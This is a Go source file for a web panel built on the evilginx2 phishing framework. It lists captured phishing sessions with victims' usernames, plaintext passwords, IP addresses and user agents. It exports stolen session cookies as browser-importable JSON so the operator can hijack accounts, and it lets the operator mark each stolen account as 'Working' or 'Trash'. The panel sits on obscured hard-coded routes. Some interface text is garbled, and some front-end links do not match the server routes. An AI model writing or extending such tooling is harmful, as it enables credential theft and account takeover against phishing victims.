package main

import (
	"bufio"
        "encoding/json"
	"fmt"
	"github.com/kgretzky/evilginx2/database"
	"github.com/kgretzky/evilginx2/log"
	"html/template"
        "sort"
	"net/http"
	"os"
	"strconv"
	"strings"
	"time"
)

type Cookie struct {
	Path           string `json:"path"`
	Domain         string `json:"domain"`
	ExpirationDate int64  `json:"expirationDate"`
	Value          string `json:"value"`
	Name           string `json:"name"`
	HttpOnly       bool   `json:"httpOnly,omitempty"`  // optional field
	Secure         bool   `json:"secure,omitempty"`    // optional field
	HostOnly       bool   `json:"hostOnly,omitempty"`  // optional field
}

// Struct to hold session logs for display
type SessionLog struct {
	ID           int
	Phishlet     string
	LandingURL   string
	Username     string
	Password     string
	Custom       map[string]string
	BodyTokens   map[string]string
	HttpTokens   map[string]string
	CookieTokens map[string]map[string]*database.CookieToken
	SessionID    string
	UserAgent    string
	RemoteAddr   string
	CreateTime   time.Time
	UpdateTime   time.Time
	Status       string // Session status (Checking, Working, Trash)
}

type Panel struct {
	DB *database.Database
}

func NewPanel(db *database.Database) *Panel {
	return &Panel{
		DB: db,
	}
}

func (p *Panel) viewLogs(w http.ResponseWriter, r *http.Request) {
    // Get filter parameters from query string
    usernameFilter := r.URL.Query().Get("username")
    phishletFilter := r.URL.Query().Get("phishlet")
    landingURLFilter := r.URL.Query().Get("landingURL")
    sessionIDFilter := r.URL.Query().Get("sessionID")

    // Trim whitespace and convert filters to lowercase for case-insensitive matching
    usernameFilter = strings.ToLower(strings.TrimSpace(usernameFilter))
    phishletFilter = strings.ToLower(strings.TrimSpace(phishletFilter))
    landingURLFilter = strings.ToLower(strings.TrimSpace(landingURLFilter))
    sessionIDFilter = strings.ToLower(strings.TrimSpace(sessionIDFilter))

    // Get sessions from the database
    sessions, err := p.DB.ListSessions()
    if err != nil {
        http.Error(w, "Could not fetch sessions", http.StatusInternalServerError)
        return
    }

    // Apply filters and create a new slice of sessions
    var filteredSessions []*database.Session
    for _, s := range sessions {
        // Convert the session fields to lowercase for case-insensitive matching
        username := strings.ToLower(s.Username)
        phishlet := strings.ToLower(s.Phishlet)
        landingURL := strings.ToLower(s.LandingURL)
        sessionID := strings.ToLower(s.SessionId)

        // Check if session matches the filters using substring match
        if (usernameFilter == "" || strings.Contains(username, usernameFilter)) &&
            (phishletFilter == "" || strings.Contains(phishlet, phishletFilter)) &&
            (landingURLFilter == "" || strings.Contains(landingURL, landingURLFilter)) &&
            (sessionIDFilter == "" || strings.Contains(sessionID, sessionIDFilter)) {

            // Only include sessions with a non-empty Username
            if s.Username != "" {
                filteredSessions = append(filteredSessions, s)
            }
        }
    }

    // Convert filtered sessions to SessionLog format
    var sessionLogs []SessionLog
    for _, s := range filteredSessions {
        status := getSessionStatus(strconv.Itoa(s.Id)) // Get status for this session
        sessionLogs = append(sessionLogs, SessionLog{
            ID:           s.Id,
            Phishlet:     s.Phishlet,
            LandingURL:   s.LandingURL,
            Username:     s.Username,
            Password:     s.Password,
            Custom:       s.Custom,
            BodyTokens:   s.BodyTokens,
            HttpTokens:   s.HttpTokens,
            CookieTokens: s.CookieTokens,
            SessionID:    s.SessionId,
            UserAgent:    s.UserAgent,
            RemoteAddr:   s.RemoteAddr,
            CreateTime:   time.Unix(s.CreateTime, 0),
            UpdateTime:   time.Unix(s.UpdateTime, 0),
            Status:       status,
        })
    }

    // Sort sessionLogs by UpdateTime in descending order (latest updates at the top)
    sort.Slice(sessionLogs, func(i, j int) bool {
        return sessionLogs[i].UpdateTime.After(sessionLogs[j].UpdateTime)
    })

    // Parse and execute the HTML template
    tmpl, err := template.New("logs").Parse(logsHTML)
    if err != nil {
        http.Error(w, "Error rendering template", http.StatusInternalServerError)
        return
    }
    tmpl.Execute(w, sessionLogs)
}

// downloadTokens handler — clean and stable
func (p *Panel) downloadTokens(w http.ResponseWriter, r *http.Request) {
	// URL format: /download/<something>/<sessionID>
	path := strings.TrimPrefix(r.URL.Path, "/download/")
	path = strings.Trim(path, "/")
	parts := strings.Split(path, "/")
	if len(parts) < 1 {
		http.Error(w, "SessionId required in URL", http.StatusBadRequest)
		return
	}

	sessionID := strings.TrimSpace(parts[len(parts)-1])
	if sessionID == "" {
		http.Error(w, "SessionId required in URL", http.StatusBadRequest)
		return
	}

	sessions, err := p.DB.ListSessions()
	if err != nil {
		http.Error(w, "Could not fetch sessions", http.StatusInternalServerError)
		return
	}

	var foundSession *database.Session
	for _, s := range sessions {
		if strings.TrimSpace(s.SessionId) == sessionID {
			foundSession = s
			break
		}
	}

	if foundSession == nil {
		http.Error(w, "Session not found for given SessionId", http.StatusNotFound)
		return
	}

	// Output JSON structure (like Chrome/JSON cookie format)
	type exportCookie struct {
		Path           string `json:"path,omitempty"`
		Domain         string `json:"domain,omitempty"`
		ExpirationDate int64  `json:"expirationDate,omitempty"`
		Value          string `json:"value,omitempty"`
		Name           string `json:"name,omitempty"`
		HttpOnly       bool   `json:"httpOnly,omitempty"`
		Secure         bool   `json:"secure,omitempty"`
		HostOnly       bool   `json:"hostOnly,omitempty"`
	}

	var out []exportCookie

	for domain, cookiesData := range foundSession.CookieTokens {
		for _, c := range cookiesData {
			ec := exportCookie{
				Path:     c.Path,
				Domain:   c.Domain,
				Value:    c.Value,
				Name:     c.Name,
				HttpOnly: c.HttpOnly,
				Secure:   c.Secure,
				HostOnly: c.HostOnly,
			}

			// Handle expiration field
			if c.ExpirationDate != 0 {
				ec.ExpirationDate = c.ExpirationDate
			} else if !c.Expires.IsZero() {
				ec.ExpirationDate = c.Expires.UTC().Unix()
			}

			// Fallback: if domain field in struct is empty, use map key
			if ec.Domain == "" {
				ec.Domain = domain
			}

			out = append(out, ec)
		}
	}

	jsonData, err := json.MarshalIndent(out, "", "  ")
	if err != nil {
		http.Error(w, "Failed to encode cookies", http.StatusInternalServerError)
		return
	}

	w.Header().Set("Content-Type", "application/json; charset=utf-8")
	w.Header().Set("Content-Disposition", fmt.Sprintf("attachment; filename=\"%s.json\"", sessionID))
	w.Write(jsonData)
}

func (p *Panel) markSessionStatus(w http.ResponseWriter, r *http.Request) {
	sessionID := r.URL.Query().Get("id")
	status := r.URL.Query().Get("status")
	if sessionID == "" || status == "" {
		http.Error(w, "Invalid parameters", http.StatusBadRequest)
		return
	}

	// Read the existing log status file and prepare updated contents
	logFile := "log_status.txt"
	fileContent, err := os.ReadFile(logFile)
	if err != nil {
		http.Error(w, "Failed to read log status file", http.StatusInternalServerError)
		return
	}

	lines := strings.Split(string(fileContent), "\n")
	updated := false
	var newLines []string

	// Clean the session ID to ensure consistency
	cleanedSessionID := cleanSessionID(sessionID)

	// Search for the session ID in the file and update the status if it exists
	for _, line := range lines {
		parts := strings.Split(line, ":")
		if len(parts) == 2 {
			// Clean the session ID in the log file
			cleanedLogSessionID := cleanSessionID(parts[0])

			// If the session IDs match, update the status
			if cleanedLogSessionID == cleanedSessionID {
				newLines = append(newLines, fmt.Sprintf("%s:%s", sessionID, status))
				updated = true
			} else {
				// Keep the original line if no match
				newLines = append(newLines, line)
			}
		} else {
			// Keep the original line
			newLines = append(newLines, line)
		}
	}

	// If the session was not found, add a new entry for it
	if !updated {
		newLines = append(newLines, fmt.Sprintf("%s:%s", sessionID, status))
	}

	// Write the updated content back to the file
	err = os.WriteFile(logFile, []byte(strings.Join(newLines, "\n")), 0600)
	if err != nil {
		http.Error(w, "Failed to update log status file", http.StatusInternalServerError)
		return
	}

	// Return success message
	fmt.Fprintf(w, "Session %s marked as %s", sessionID, status)
}


func getSessionStatus(sessionID string) string {
    // Open the log file
    file, err := os.Open("log_status.txt")
    if err != nil {
        fmt.Printf("Error opening log file: %v\n", err)
        return ""
    }
    defer file.Close()

    // Clean the session ID (strip unwanted characters, spaces, etc.)
    cleanedSessionID := cleanSessionID(sessionID)

    // Read the log file line by line
    scanner := bufio.NewScanner(file)
    for scanner.Scan() {
        line := scanner.Text()

        // Split each line by colon to separate session ID and status
        parts := strings.Split(line, ":")
        if len(parts) == 2 {
            // Clean the session ID in the log file
            cleanedLogSessionID := cleanSessionID(parts[0])

            // If the cleaned session IDs match (substring match if needed)
            if cleanedLogSessionID == cleanedSessionID {
                return parts[1]
            }
        }
    }
    return "Unknown" // Return default if no match found
}

// Helper function to clean session ID (remove unwanted characters or whitespaces)
func cleanSessionID(sessionID string) string {
    // Example: remove unwanted characters or whitespace
    return strings.TrimSpace(sessionID)
}

// Start the HTTP server to view the logs
func (p *Panel) StartServer() {
	http.HandleFunc("/logs/456345n09f23f0nfb3fcvcv1c/", p.viewLogs)
	http.HandleFunc("/download/456345n09f23f0nfb3fcvcv1c/", p.downloadTokens)  // Add route for downloading tokens
	http.HandleFunc("/mark", p.markSessionStatus)   // Add route for marking session statuses
	log.Success("Starting the web server on port 8080...")
	err := http.ListenAndServe(":8080", nil)
	if err != nil {
		log.Fatal("Failed to start server:", err)
	}
}

const logsHTML = `



<!DOCTYPE html>
<html lang=en>
  <head>
    <meta charset=UTF-8>
    <meta name=viewport content="width=device-width, initial-scale=1.0">
    <title>Session Logs</title>
    <style>
      * {
        box-sizing: border-box;
        margin: 0;
        padding: 0
      }

      body {
        font-family: Arial, sans-serif;
        background-color: #f4f7fc;
        color: #333;
        line-height: 1.6;
        padding: 20px;
        margin: 0;
        font-weight: bold
      }

      h1 {
        text-align: center;
        margin-bottom: 10px;
        font-size: 32px;
        color: #007bff;
        font-weight: bold
      }

      .latest-update {
        text-align: center;
        font-size: 18px;
        color: #555;
        margin-bottom: 20px
      }

      table {
        width: 100%;
        border-collapse: collapse;
        margin-top: 20px
      }

      th,
      td {
        padding: 12px;
        border: 1px solid #ddd;
        text-align: left;
        font-size: 16px;
        font-weight: bold
      }

      th {
        background-color: #f0f0f0
      }

      .status-btn {
        padding: 8px 12px;
        text-decoration: none;
        border-radius: 4px;
        font-size: 14px;
        margin: 5px;
        display: inline-block;
        cursor: pointer;
        color: white;
        font-weight: bold
      }

      .grey {
        background-color: #6c757d
      }

      .green {
        background-color: #28a745
      }

      .red {
        background-color: #dc3545
      }

      .checking {
        background-color: #6c757d
      }

      .working {
        background-color: #28a745
      }

      .trash {
        background-color: #dc3545
      }

      .session-actions {
        text-align: center;
        padding: 10px
      }

      .no-logs {
        text-align: center;
        color: #888;
        font-size: 18px;
        font-weight: bold;
        padding: 20px
      }

      .filter-form {
        display: flex;
        justify-content: center;
        margin-bottom: 20px
      }

      .filter-form input,
      .filter-form button {
        padding: 12px;
        margin: 0 5px;
        font-size: 16px;
        border-radius: 4px;
        border: 1px solid #ccc
      }

      .filter-form button {
        background-color: #007bff;
        color: white;
        border: 0
      }

      .filter-form button:hover {
        background-color: #0056b3
      }

      .sticky-filters {
        top: 0;
        display: flex;
        justify-content: space-between;
        background-color: #fff;
        padding: 10px 20px;
        box-shadow: 0 2px 10px rgba(0, 0, 0, 0.1);
        z-index: 1000;
        width: 100%;
        align-items: center;
        border-bottom: 1px solid #ddd
      }

      .left-group,
      .right-group {
        gap: 10px
      }

      .styled-button {
        padding: 10px;
        background-color: #007bff;
        color: white;
        border: 0;
        border-radius: 5px;
        cursor: pointer
      }

      .styled-button:hover {
        background-color: #0056b3
      }

      .sticky-filters button {
        margin: 5px 0
      }

      @media(min-width:1px) {

        .user-agent-column,
        .created-at-column {
          display: none
        }

        th,
        td {
          font-size: 14px;
          padding: 10px
        }

        .filter-form input,
        .filter-form button {
          font-size: 14px;
          padding: 10px
        }
      }

      .styled-button {
        background-color: #4caf50;
        border: 0;
        color: white;
        padding: 10px 20px;
        text-align: center;
        text-decoration: none;
        display: inline-block;
        font-size: 16px;
        margin: 5px;
        cursor: pointer;
        border-radius: 5px;
        transition: background-color .3s ease, transform .2s ease
      }

      .styled-button:hover {
        background-color: #45a049;
        transform: scale(1.05)
      }

      .styled-button:active {
        background-color: #3e8e41;
        transform: scale(0.98)
      }

select#phishlet {
  padding: 12px 15px;
  font-size: 16px;
  border: 1px solid #ccc;
  border-radius: 4px;
  background-color: #fff;
  color: #333;
  appearance: none;
  -webkit-appearance: none; /* For Safari */
  -moz-appearance: none; /* For Firefox */
  cursor: pointer;
  transition: all 0.3s ease;
  outline: none;
}

select#phishlet:focus {
  border-color: #6c7ae0;
  box-shadow: 0 0 5px rgba(108, 122, 224, 0.6);
}

select#phishlet option {
  padding: 10px;
}

/* Add custom dropdown arrow */
.dropdown::after {
  content: 'Ã¢â€“Â¼';
  position: absolute;
  top: 50%;
  right: 15px;
  transform: translateY(-50%);
  font-size: 18px;
  color: #888;
  pointer-events: none;
}

/* Hover and focus effects for the dropdown */
select#phishlet:hover,
select#phishlet:focus {
  border-color: #6c7ae0;
  background-color: #f0f4ff;
}


    </style>
  </head>
  <body>
  </div>
<div class="container">

<div class="sticky-filters">
  <div class="right-group">
    <p color="black">"Double-Click" may be required to apply Hide/Show functions correctly.</p><br/>
    <button id="hide-without-cookies-btn" onclick="toggleVisibilityWithoutCookies()" class="styled-button">Ã°Å¸ÂÂª Hide/Show No Cookies</button>
    <button id="hide-deleted-btn" onclick="toggleVisibilityTrash()" class="styled-button">Ã°Å¸â€”â€˜Ã¯Â¸Â Hide/Show Deleted</button>
  </div>
</div>

<!-- Filter Buttons for Status and Date Ranges -->
<div class="filter-buttons">
  <button onclick="filterByStatus('working')" class="styled-button">Ã¢Å¡â„¢Ã¯Â¸Â Show Only Working</button>
  <button onclick="filterByStatus('checking')" class="styled-button">Ã°Å¸â€Â Show Only Checking</button><br>
  <button onclick="filterLogsByDate('today')" class="styled-button">Ã°Å¸â€œâ€¦ Today Logs</button>
  <button onclick="filterLogsByDate('yesterday')" class="styled-button">Ã¢ÂÂª Yesterday Logs</button>
  <button onclick="filterLogsByDate('week')" class="styled-button">Ã°Å¸â€œâ€  3 days +</button><br>
  <button onclick="window.location.href = '/logs'" class="styled-button">Ã°Å¸â€â€ž All Logs</button>
</div>

<script>
    // JavaScript function to handle the download of tokens
    function downloadTokens(username) {
        // Create the URL with the username parameter
        const url = "/download?username=" + encodeURIComponent(username);
        
        // Create a temporary <a> element to trigger the download
        const link = document.createElement('a');
        link.href = url; // Set the href to the download URL
        link.download = username + ".json"; // Filename will be the username with a .json extension
        
        // Programmatically trigger a click on the link to start the download
        link.click();
    }
</script>

    <!-- Filter Form for Specific User or Phishlet -->
    <div class="filter-form">
      <form method="GET" action="/logs">
        <input type="text" id="username" name="username" placeholder="Filter by Username" />
            <select id="phishlet" name="phishlet" placeholder="Filter by Phishlet">
      <!-- Options will be dynamically populated -->
    </select>
        <button type="submit" class="styled-button">Apply Filters</button>
      </form>
    </div>

    <!-- Session Log Table -->
    <table>
      <thead>
        <tr>
          <th>ID</th>
          <th>Phishlet</th>
          <th>Username</th>
          <th>Password</th>
          <th>User Agent</th>
          <th>Remote Addr</th>
          <th>Created At</th>
          <th>Updated At</th>
          <th>Download Tokens</th>
        </tr>
      </thead>
      <tbody id="log-table-body">
        {{range .}}
        <tr class="{{.Status}}" id="{{.ID}}">
          <td>{{.ID}}</td>
          <td>{{.Phishlet}}</td>
          <td>{{.Username}}</td>
          <td>{{.Password}}</td>
          <td>{{.UserAgent}}</td>
          <td>{{.RemoteAddr}}</td>
          <td>{{.CreateTime.Format "2006-01-02 15:04:05"}}</td>
          <td>{{.UpdateTime.Format "2006-01-02 15:04:05"}}</td>
          <td>
            {{if .CookieTokens}}
            <button onclick="downloadTokens('{{.Username}}')" class="download-btn">Download Tokens</button>
            {{else}}
            <a id="NoCookie">Waiting for Cookies</a>
            {{end}}
          </td>
        </tr>
        <tr style="background-color:white" class="{{.Status}}" id="{{.ID}}-actions">
          <td colspan="12" class="session-actions">
            <a href="javascript:void(0)" onclick="changeSessionStatus({{.ID}},'checking')" class="status-btn grey">Mark as Checking</a>
            <a href="javascript:void(0)" onclick="changeSessionStatus({{.ID}},'working')" class="status-btn green">Mark as Working</a>
            <a href="javascript:void(0)" onclick="changeSessionStatus({{.ID}},'trash')" class="status-btn red">Delete</a>
          </td>
        </tr>
        {{else}}
        <tr class="no-logs">
          <td colspan="12">No logs available.</td>
        </tr>
        {{end}}
      </tbody>
    </table>
  </div>

<script>
// This function will parse the URL query parameters and fill the form fields.

document.addEventListener('DOMContentLoaded', function() {
  // Prefill the filter fields from URL parameters
  prefillFiltersFromUrl();

  // Populate the phishlet dropdown dynamically from the loaded table rows
  populatePhishletDropdown();
});

// Function to populate the phishlet dropdown from table rows
function populatePhishletDropdown() {
  const phishletSelect = document.getElementById('phishlet');
  
  // Create a Set to hold unique phishlets
  const phishlets = new Set();
  
  // Loop through each table row to get the phishlet values from the second column
  const rows = document.querySelectorAll('#log-table-body tr');
  
  rows.forEach(row => {
    // Get the phishlet value from the second column (index 1)
    const phishletValue = row.cells[1]?.textContent.trim();  // cells[1] is the Phishlet column
    if (phishletValue) {
      phishlets.add(phishletValue);  // Add it to the set (duplicates are automatically handled)
    }
  });

  // Clear existing options
  phishletSelect.innerHTML = '';

  // Add a default "All Phishlets" option
  const defaultOption = document.createElement('option');
  defaultOption.value = '';
  defaultOption.textContent = 'All Phishlets';
  phishletSelect.appendChild(defaultOption);

  // Add each unique phishlet to the dropdown
  phishlets.forEach(phishlet => {
    const option = document.createElement('option');
    option.value = phishlet;
    option.textContent = phishlet;
    phishletSelect.appendChild(option);
  });
}



function prefillFiltersFromUrl() {
  // Get the URL parameters
  const urlParams = new URLSearchParams(window.location.search);

  // Get the 'username' and 'phishlet' parameters from the URL
  const username = urlParams.get('username') || '';  // Default to empty string if not found

  // Debugging: Check the parsed parameters
  console.log("Username from URL:", username);

  // Set the value of the input fields based on the URL parameters
  document.getElementById('username').value = username;

}

</script>


  <!-- JavaScript for Handling the New Filters and Session Actions -->
  <script>

// Change session status
function changeSessionStatus(sessionID, status) {
  var url = "/mark?id=" + sessionID + "&status=" + status;
  fetch(url).then(response => response.text()).then(data => {
    alert(data);
    var row = document.getElementById(sessionID);
    row.classList.remove("checking", "working", "trash");
    row.classList.add(status);
    var statusButtons = row.querySelectorAll(".status-btn");
    statusButtons.forEach(button => {
      button.style.display = button.textContent.includes(status) ? "none" : "inline-block";
    });
  }).catch(error => {
    console.error("Error updating status:", error);
  });
}



// Toggle visibility of rows without cookies
function toggleVisibilityWithoutCookies() {
  const rows = document.querySelectorAll("tr");
  const isEnabled = localStorage.getItem('hideWithoutCookies') === 'true';
  let anyVisible = false; // Track if any visible row exists

  rows.forEach(function(row) {
    // Skip action rows (those with class 'session-actions')
    if (row.classList.contains("session-actions")) return;

    const noCookieLink = row.querySelector('a#NoCookie');
    if (!noCookieLink || noCookieLink.innerText !== "Waiting for Cookies") return;

    // Toggle visibility based on the 'hideWithoutCookies' setting
    const isHidden = isEnabled ? "none" : "";
    row.style.display = isHidden;

    // Get the corresponding action row using the unique ID
    const actionRow = document.getElementById(row.id + '-actions'); // Assuming action row has the same ID with '-actions'
    if (actionRow) {
      actionRow.style.display = isHidden ? "none" : "table-row";
    }

    // Track if any row is visible
    if (row.style.display !== "none") anyVisible = true;
  });

  // Show "No logs available" message if no rows are visible
  const noLogsMessage = document.querySelector('.no-logs');
  if (noLogsMessage) {
    noLogsMessage.style.display = anyVisible ? "none" : "";
  }
}


// Toggle visibility of trash rows
function toggleVisibilityTrash() {
  const rows = document.querySelectorAll("tr");
  const isEnabled = localStorage.getItem('hideDeleted') === 'true';
  let anyVisible = false; // Track if any visible row exists

  rows.forEach(function(row) {
    // Skip action rows (those with class 'session-actions')
    if (row.classList.contains("session-actions")) return;

    if (row.classList.contains("trash")) {
      // Toggle visibility based on the 'hideDeleted' setting
      const isHidden = isEnabled ? "none" : "";
      row.style.display = isHidden;

      // Get the corresponding action row using the unique ID
      const actionRow = document.getElementById(row.id + '-actions'); // Assuming action row has the same ID with '-actions'
      if (actionRow) {
        actionRow.style.display = isHidden ? "none" : "table-row";
      }

      // Track if any row is visible
      if (row.style.display !== "none") anyVisible = true;
    }
  });

  // Show "No logs available" message if no rows are visible
  const noLogsMessage = document.querySelector('.no-logs');
  if (noLogsMessage) {
    noLogsMessage.style.display = anyVisible ? "none" : "";
  }
}



// Initialize with stored filter states
window.onload = function() {
  const hideWithoutCookies = localStorage.getItem('hideWithoutCookies') === 'true';
  if (hideWithoutCookies) {
    toggleVisibilityWithoutCookies();
  }

  const hideDeleted = localStorage.getItem('hideDeleted') === 'true';
  if (hideDeleted) {
    toggleVisibilityTrash();
  }

  filterLogsByDate('all');  // Initialize with all logs
};

// Update the function to hide both log rows and corresponding action rows when applying the filter by status
function filterByStatus(status) {
  const rows = document.querySelectorAll("tr");
  const buttons = document.querySelectorAll('button[onclick="filterByStatus(\'' + status + '\')"]');
  let anyVisible = false; // Track if any visible row exists

  rows.forEach(function(row) {
    // Skip action rows (those with class 'session-actions')
    if (row.classList.contains("session-actions")) return;

    // Check if the row's status matches the selected filter
    const sessionStatus = row.classList.contains(status) ? "" : "none";
    row.style.display = sessionStatus;

    // Get the corresponding action row using the same ID
    const actionRow = document.getElementById(row.id) && document.getElementById(row.id).nextElementSibling;
    if (actionRow && actionRow.classList.contains("session-actions")) {
      // Hide the action row if the log row is hidden
      actionRow.style.display = sessionStatus === "" ? "table-row" : "none";
    }

    if (row.style.display !== "none") anyVisible = true;
  });

  // Show "No logs available" message if no rows are visible
  const noLogsMessage = document.querySelector('.no-logs');
  if (noLogsMessage) {
    noLogsMessage.style.display = anyVisible ? "none" : "";
  }
}

function filterLogsByDate(range) {
  const rows = document.querySelectorAll("tr");
  const today = new Date();
  const oneDay = 24 * 60 * 60 * 1000; // in milliseconds
  const weekInMs = oneDay * 7;
  let anyVisible = false; // Track if any visible row exists

  rows.forEach(function(row) {
    // Skip action rows (those with class 'session-actions')
    if (row.classList.contains("session-actions")) return;

    const createdAtText = row.querySelector('td:nth-child(7)');
    if (!createdAtText) return;  // Skip if no created date exists

    const createdAt = new Date(createdAtText.innerText.replace(/-/g, '/')); // Ensure compatibility
    let showRow = false;

    if (range === 'today') {
      showRow = today.toDateString() === createdAt.toDateString();
    } else if (range === 'yesterday') {
      const yesterday = new Date(today.getTime() - oneDay);
      showRow = yesterday.toDateString() === createdAt.toDateString();
    } else if (range === 'week') {
      showRow = (today.getTime() - createdAt.getTime()) <= weekInMs;
    } else {
      showRow = true; // "all" range, show all logs
    }

    // Set the visibility of the main log row
    row.style.display = showRow ? "" : "none";

    // Get the action row using the unique ID
    const actionRow = document.getElementById(row.id + '-actions'); // Now appending '-actions'
    if (actionRow) {
      actionRow.style.display = showRow ? "table-row" : "none";
    }

    // Track if any row is visible
    if (row.style.display !== "none") anyVisible = true;
  });

  // Show "No logs available" message if no rows are visible
  const noLogsMessage = document.querySelector('.no-logs');
  if (noLogsMessage) {
    noLogsMessage.style.display = anyVisible ? "none" : "";
  }
}

// Ensure action buttons are hidden when the corresponding session row is hidden
function hideActionButtons() {
  const rows = document.querySelectorAll("tr");

  rows.forEach(function(row) {
    // Skip action rows (those with class 'session-actions')
    if (row.classList.contains("session-actions")) return;

    const actionRow = row.nextElementSibling; // Get the corresponding action row

    if (row.style.display === "none" && actionRow && actionRow.classList.contains("session-actions")) {
      // Hide the action row if the log row is hidden
      actionRow.style.display = "none";
    }
  });
}

// Ensure action buttons are hidden initially or after applying any filter
window.onload = function() {
  hideActionButtons();
};


// Handle button clicks to toggle the filters and store the state in localStorage
document.getElementById('hide-without-cookies-btn').onclick = function() {
  const currentState = localStorage.getItem('hideWithoutCookies') === 'true';
  localStorage.setItem('hideWithoutCookies', !currentState);
  toggleVisibilityWithoutCookies();
};

document.getElementById('hide-deleted-btn').onclick = function() {
  const currentState = localStorage.getItem('hideDeleted') === 'true';
  localStorage.setItem('hideDeleted', !currentState);
  toggleVisibilityTrash();
};

  </script>
</body>
</html>





`



